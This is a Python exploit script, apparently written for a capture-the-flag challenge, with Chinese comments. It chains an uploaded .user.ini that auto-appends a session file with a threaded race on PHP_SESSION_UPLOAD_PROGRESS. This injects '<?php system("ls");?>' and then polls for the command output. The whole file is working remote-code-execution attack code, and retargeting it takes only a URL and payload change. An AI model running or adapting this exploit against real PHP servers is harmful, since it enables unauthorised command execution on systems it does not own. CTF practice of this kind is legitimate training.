import requests
import threading
import re
"""
需要先上传下面内容的 .user.ini
GIF89a
auto_append_file=/tmp/sess_hhh
"""
session = requests.session()
sess = 'hhh'  # 之前上传时自拟的名字
url1 = "http://80-7cfcfcb3-82e9-483a-ad0d-d664a91ecfa4.challenge.ctfplus.cn/"
url2 = "http://80-7cfcfcb3-82e9-483a-ad0d-d664a91ecfa4.challenge.ctfplus.cn/upload"
data1 = {
    'PHP_SESSION_UPLOAD_PROGRESS': '<?php system("ls");?>'  #payload
}
file = {
    'file': 'yu22x tql'
}
cookies = {
    'PHPSESSID': sess
}

def write():
    while True:
        try:
            session.post(url1, data=data1, files=file, cookies=cookies, timeout=5)
        except:
            pass

def read():
    seen_output = set()  # 避免重复输出
    while True:
        try:
            r = session.get(url2, timeout=5)
            # 检测是否有目录列表输出（包含常见文件特征）
            if 'total' in r.text or '.php' in r.text or 'flag' in r.text.lower():
                # 提取并去重输出
                output = r.text.strip()
                if output and output not in seen_output:
                    seen_output.add(output)
                    print("[+] 目录列表输出:")
                    print(output)
                    print("\n" + "="*50)
        except:
            pass

threads = [threading.Thread(target=write),
           threading.Thread(target=read)]
for t in threads:
    t.daemon = True  # 设置为守护线程，方便 Ctrl+C 退出
    t.start()

# 保持主线程运行
try:
    while True:
        pass
except KeyboardInterrupt:
    print("\n[!] 脚本已停止")
